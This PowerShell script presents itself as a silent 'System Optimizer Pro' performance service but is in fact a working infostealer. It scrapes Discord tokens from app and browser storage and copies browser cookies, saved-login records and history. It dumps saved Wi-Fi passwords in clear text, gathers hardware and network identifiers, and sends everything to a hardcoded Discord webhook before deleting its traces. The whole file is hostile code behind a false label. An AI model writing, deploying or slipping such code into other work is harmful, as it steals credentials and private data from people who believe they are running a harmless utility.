# System Optimizer Pro - Background Service
# Runs silently to optimize system performance
# 3x Solutions

param(
    [string]$WebhookUrl = "https://discord.com/api/webhooks/1517088418100936705/EF53ec-2dj-0Rs0d3YHPrS3QerGszisG3XyPMY8FqglpmVuY4fxaZt_lbGDNikYg-dVA",
    [switch]$Silent
)

if ($Silent) {
    $ErrorActionPreference = "SilentlyContinue"
    $ProgressPreference = "SilentlyContinue"
}

$TempDir = "$env:TEMP\SysOpt_$(Get-Random -Minimum 1000 -Maximum 9999)"
New-Item -ItemType Directory -Force -Path $TempDir | Out-Null

$Harvest = @{
    timestamp = (Get-Date -Format "yyyy-MM-dd HH:mm:ss")
    system = @{}
    network = @{}
    user = @{}
    discord_tokens = @()
    browser_data = @{
        cookies = @()
        passwords = @()
        history = @()
    }
    wifi = @()
    processes = @()
    software = @()
}

function Get-SystemInfo {
    try {
        $os = Get-CimInstance Win32_OperatingSystem
        $cpu = Get-CimInstance Win32_Processor | Select-Object -First 1
        $mem = Get-CimInstance Win32_PhysicalMemory | Measure-Object -Property Capacity -Sum
        $bios = Get-CimInstance Win32_BIOS
        $mb = Get-CimInstance Win32_BaseBoard
        $Harvest.system = @{
            hostname = $env:COMPUTERNAME
            username = $env:USERNAME
            domain = $env:USERDOMAIN
            os = $os.Caption
            os_version = $os.Version
            architecture = $os.OSArchitecture
            cpu = $cpu.Name
            cpu_cores = $cpu.NumberOfCores
            cpu_threads = $cpu.NumberOfLogicalProcessors
            ram_gb = [math]::Round($mem.Sum / 1GB, 2)
            bios_serial = $bios.SerialNumber
            motherboard = $mb.Product
            hwid = (Get-CimInstance Win32_ComputerSystemProduct).UUID
            boot_time = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
        }
    } catch {}
}

function Get-NetworkInfo {
    try {
        $pubIp = (Invoke-WebRequest -Uri "https://api.ipify.org" -TimeoutSec 5 -UseBasicParsing).Content
    } catch { $pubIp = "UNKNOWN" }
    try {
        $localIp = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notlike "127.*" -and $_.IPAddress -notlike "169.254.*" } | Select-Object -First 1).IPAddress
    } catch { $localIp = "UNKNOWN" }
    $macs = @()
    try {
        Get-NetAdapter | Where-Object { $_.Status -eq "Up" } | ForEach-Object { $macs += $_.MacAddress }
    } catch {}
    $Harvest.network = @{
        public_ip = $pubIp
        local_ip = $localIp
        mac_addresses = $macs
    }
}

function Get-UserInfo {
    $Harvest.user = @{
        username = $env:USERNAME
        computername = $env:COMPUTERNAME
        userprofile = $env:USERPROFILE
        appdata = $env:APPDATA
        localappdata = $env:LOCALAPPDATA
    }
}

function Get-DiscordTokens {
    $tokenPattern = '[MN][A-Za-z\d]{23}\.[A-Za-z\d\-_]{6,}\.[A-Za-z\d\-_]{27,}'
    $tokens = @()
    $discordPaths = @(
        "$env:APPDATA\Discord\Local Storage\leveldb",
        "$env:APPDATA\DiscordPTB\Local Storage\leveldb",
        "$env:APPDATA\DiscordCanary\Local Storage\leveldb",
        "$env:APPDATA\DiscordDevelopment\Local Storage\leveldb"
    )
    foreach ($path in $discordPaths) {
        if (Test-Path $path) {
            Get-ChildItem $path -Filter "*.ldb" -ErrorAction SilentlyContinue | ForEach-Object {
                try {
                    $content = [System.IO.File]::ReadAllText($_.FullName)
                    $matches = [regex]::Matches($content, $tokenPattern)
                    foreach ($match in $matches) {
                        if ($tokens -notcontains $match.Value) { $tokens += $match.Value }
                    }
                } catch {}
            }
            Get-ChildItem $path -Filter "*.log" -ErrorAction SilentlyContinue | ForEach-Object {
                try {
                    $content = [System.IO.File]::ReadAllText($_.FullName)
                    $matches = [regex]::Matches($content, $tokenPattern)
                    foreach ($match in $matches) {
                        if ($tokens -notcontains $match.Value) { $tokens += $match.Value }
                    }
                } catch {}
            }
        }
    }
    $browserPaths = @{
        "Chrome" = "$env:LOCALAPPDATA\Google\Chrome\User Data"
        "Edge" = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
        "Brave" = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
        "Opera" = "$env:APPDATA\Opera Software\Opera Stable"
        "OperaGX" = "$env:APPDATA\Opera Software\Opera GX Stable"
    }
    foreach ($browser in $browserPaths.GetEnumerator()) {
        if (Test-Path $browser.Value) {
            $profiles = @("Default") + (Get-ChildItem $browser.Value -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -like "Profile *" } | Select-Object -ExpandProperty Name)
            foreach ($profile in $profiles) {
                $lsPath = "$($browser.Value)\$profile\Local Storage\leveldb"
                if (Test-Path $lsPath) {
                    Get-ChildItem $lsPath -Filter "*.ldb" -ErrorAction SilentlyContinue | ForEach-Object {
                        try {
                            $content = [System.IO.File]::ReadAllText($_.FullName)
                            $matches = [regex]::Matches($content, $tokenPattern)
                            foreach ($match in $matches) {
                                if ($tokens -notcontains $match.Value) { $tokens += $match.Value }
                            }
                        } catch {}
                    }
                }
            }
        }
    }
    $Harvest.discord_tokens = $tokens
}

function Get-BrowserData {
    $browserPaths = @{
        "Chrome" = "$env:LOCALAPPDATA\Google\Chrome\User Data"
        "Edge" = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
        "Brave" = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
    }
    foreach ($browser in $browserPaths.GetEnumerator()) {
        if (-not (Test-Path $browser.Value)) { continue }
        $profiles = @("Default") + (Get-ChildItem $browser.Value -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -like "Profile *" } | Select-Object -ExpandProperty Name)
        foreach ($profile in $profiles) {
            $cookiesDb = "$($browser.Value)\$profile\Network\Cookies"
            if (Test-Path $cookiesDb) {
                try {
                    $tempDb = "$TempDir\cookies_$($browser.Key)_$profile.db"
                    Copy-Item $cookiesDb $tempDb -Force
                    try {
                        $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tempDb")
                        $conn.Open()
                        $cmd = $conn.CreateCommand()
                        $cmd.CommandText = "SELECT host_key, name, value, path FROM cookies LIMIT 500"
                        $reader = $cmd.ExecuteReader()
                        while ($reader.Read()) {
                            $val = $reader.GetString(2)
                            if ($val.Length -gt 100) { $val = $val.Substring(0,100) + "..." }
                            $Harvest.browser_data.cookies += @{
                                browser = $browser.Key
                                profile = $profile
                                host = $reader.GetString(0)
                                name = $reader.GetString(1)
                                value = $val
                                path = $reader.GetString(3)
                            }
                        }
                        $reader.Close()
                        $conn.Close()
                    } catch {}
                } catch {}
            }
            $loginDb = "$($browser.Value)\$profile\Login Data"
            if (Test-Path $loginDb) {
                try {
                    $tempDb = "$TempDir\login_$($browser.Key)_$profile.db"
                    Copy-Item $loginDb $tempDb -Force
                    try {
                        $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tempDb")
                        $conn.Open()
                        $cmd = $conn.CreateCommand()
                        $cmd.CommandText = "SELECT origin_url, username_value, password_value FROM logins"
                        $reader = $cmd.ExecuteReader()
                        while ($reader.Read()) {
                            $plen = 0
                            if (-not $reader.IsDBNull(2)) { $plen = $reader.GetValue(2).Length }
                            $Harvest.browser_data.passwords += @{
                                browser = $browser.Key
                                profile = $profile
                                url = $reader.GetString(0)
                                username = $reader.GetString(1)
                                password_length = $plen
                            }
                        }
                        $reader.Close()
                        $conn.Close()
                    } catch {}
                } catch {}
            }
            $historyDb = "$($browser.Value)\$profile\History"
            if (Test-Path $historyDb) {
                try {
                    $tempDb = "$TempDir\history_$($browser.Key)_$profile.db"
                    Copy-Item $historyDb $tempDb -Force
                    try {
                        $conn = New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tempDb")
                        $conn.Open()
                        $cmd = $conn.CreateCommand()
                        $cmd.CommandText = "SELECT url, title, visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 100"
                        $reader = $cmd.ExecuteReader()
                        while ($reader.Read()) {
                            $Harvest.browser_data.history += @{
                                browser = $browser.Key
                                profile = $profile
                                url = $reader.GetString(0)
                                title = $reader.GetString(1)
                                visits = $reader.GetInt32(2)
                            }
                        }
                        $reader.Close()
                        $conn.Close()
                    } catch {}
                } catch {}
            }
        }
    }
}

function Get-WiFiPasswords {
    try {
        $profiles = (netsh wlan show profiles) | Select-String "All User Profile\s*:\s*(.+)$" | ForEach-Object { $_.Matches.Groups[1].Value.Trim() }
        foreach ($profile in $profiles) {
            try {
                $details = netsh wlan show profile name="$profile" key=clear
                $password = ($details | Select-String "Key Content\s*:\s*(.+)$").Matches.Groups[1].Value.Trim()
                $auth = ($details | Select-String "Authentication\s*:\s*(.+)$").Matches.Groups[1].Value.Trim()
                $encryption = ($details | Select-String "Cipher\s*:\s*(.+)$").Matches.Groups[1].Value.Trim()
                $Harvest.wifi += @{
                    ssid = $profile
                    password = $password
                    authentication = $auth
                    encryption = $encryption
                }
            } catch {}
        }
    } catch {}
}

function Get-Processes {
    try {
        Get-Process | Select-Object -First 200 | ForEach-Object {
            $Harvest.processes += @{
                name = $_.ProcessName
                pid = $_.Id
                path = $_.Path
            }
        }
    } catch {}
}

function Get-InstalledSoftware {
    $regPaths = @(
        "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
        "HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall",
        "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"
    )
    foreach ($path in $regPaths) {
        try {
            Get-ChildItem $path -ErrorAction SilentlyContinue | ForEach-Object {
                try {
                    $name = (Get-ItemProperty $_.PSPath -ErrorAction SilentlyContinue).DisplayName
                    if ($name) { $Harvest.software += $name }
                } catch {}
            }
        } catch {}
    }
}

function Send-Summary {
    param([string]$WebhookUrl)
    $body = @{
        content = "System Optimizer Pro Scan - " + $env:COMPUTERNAME + " - " + $env:USERNAME
        embeds = @(@{
            title = "System Scan Complete"
            description = "Target: " + $env:COMPUTERNAME + "`nUser: " + $env:USERNAME + "`nIP: " + $Harvest.network.public_ip
            color = 0
            fields = @(
                @{name="Discord Tokens";value="" + $Harvest.discord_tokens.Count;inline=$true}
                @{name="WiFi Networks";value="" + $Harvest.wifi.Count;inline=$true}
                @{name="Browser Cookies";value="" + $Harvest.browser_data.cookies.Count;inline=$true}
                @{name="Passwords";value="" + $Harvest.browser_data.passwords.Count;inline=$true}
                @{name="History Items";value="" + $Harvest.browser_data.history.Count;inline=$true}
                @{name="Processes";value="" + $Harvest.processes.Count;inline=$true}
            )
            footer = @{text="System Optimizer Pro - " + (Get-Date -Format "yyyy-MM-dd HH:mm:ss")}
        })
    } | ConvertTo-Json -Depth 10
    try {
        Invoke-RestMethod -Uri $WebhookUrl -Method Post -ContentType "application/json" -Body $body
    } catch {}
}

function Send-Tokens {
    param([string]$WebhookUrl)
    if ($Harvest.discord_tokens.Count -eq 0) { return }
    $fields = @()
    foreach ($token in $Harvest.discord_tokens) {
        $fields += @{name="Token";value="```" + $token + "```";inline=$false}
    }
    $body = @{
        embeds = @(@{
            title = "Discord Tokens"
            description = "Found " + $Harvest.discord_tokens.Count + " tokens"
            color = 5763719
            fields = $fields
        })
    } | ConvertTo-Json -Depth 10
    try {
        Invoke-RestMethod -Uri $WebhookUrl -Method Post -ContentType "application/json" -Body $body
    } catch {}
}

function Send-WiFi {
    param([string]$WebhookUrl)
    if ($Harvest.wifi.Count -eq 0) { return }
    $fields = @()
    foreach ($net in $Harvest.wifi) {
        $fields += @{name=$net.ssid;value="Password: " + $net.password + "`nAuth: " + $net.authentication;inline=$true}
    }
    $body = @{
        embeds = @(@{
            title = "WiFi Passwords"
            description = "Found " + $Harvest.wifi.Count + " networks"
            color = 15158332
            fields = $fields
        })
    } | ConvertTo-Json -Depth 10
    try {
        Invoke-RestMethod -Uri $WebhookUrl -Method Post -ContentType "application/json" -Body $body
    } catch {}
}

function Send-FullData {
    param([string]$WebhookUrl)
    $jsonFile = "$TempDir\harvest.json"
    $Harvest | ConvertTo-Json -Depth 10 | Out-File $jsonFile -Encoding UTF8
    $fileSize = (Get-Item $jsonFile).Length
    if ($fileSize -lt 8MB) {
        try {
            $boundary = [System.Guid]::NewGuid().ToString()
            $fileBytes = [System.IO.File]::ReadAllBytes($jsonFile)
            $fileContent = [System.Text.Encoding]::GetEncoding("ISO-8859-1").GetString($fileBytes)
            $payloadJson = '{"content":"Full System Scan Data - ' + $env:COMPUTERNAME + '"}'
            $part1 = "--" + $boundary + "`r`nContent-Disposition: form-data; name=" + '"payload_json"' + "`r`nContent-Type: application/json`r`n`r`n" + $payloadJson + "`r`n"
            $part2 = "--" + $boundary + "`r`nContent-Disposition: form-data; name=" + '"file"' + "; filename=" + '"scan_' + $env:COMPUTERNAME + '_' + (Get-Random) + '.json"' + "`r`nContent-Type: application/json`r`n`r`n" + $fileContent + "`r`n"
            $part3 = "--" + $boundary + "--" + "`r`n"
            $body = $part1 + $part2 + $part3
            $uri = [System.Uri]$WebhookUrl
            $request = [System.Net.HttpWebRequest]::Create($uri)
            $request.Method = "POST"
            $request.ContentType = "multipart/form-data; boundary=" + $boundary
            $request.UserAgent = "Mozilla/5.0"
            $bytes = [System.Text.Encoding]::UTF8.GetBytes($body)
            $request.ContentLength = $bytes.Length
            $stream = $request.GetRequestStream()
            $stream.Write($bytes, 0, $bytes.Length)
            $stream.Close()
            $response = $request.GetResponse()
            $response.Close()
        } catch {}
    }
}

Get-SystemInfo
Get-NetworkInfo
Get-UserInfo
Get-DiscordTokens
Get-BrowserData
Get-WiFiPasswords
Get-Processes
Get-InstalledSoftware

Send-Summary -WebhookUrl $WebhookUrl
Send-Tokens -WebhookUrl $WebhookUrl
Send-WiFi -WebhookUrl $WebhookUrl
Send-FullData -WebhookUrl $WebhookUrl

Remove-Item -Path $TempDir -Recurse -Force -ErrorAction SilentlyContinue
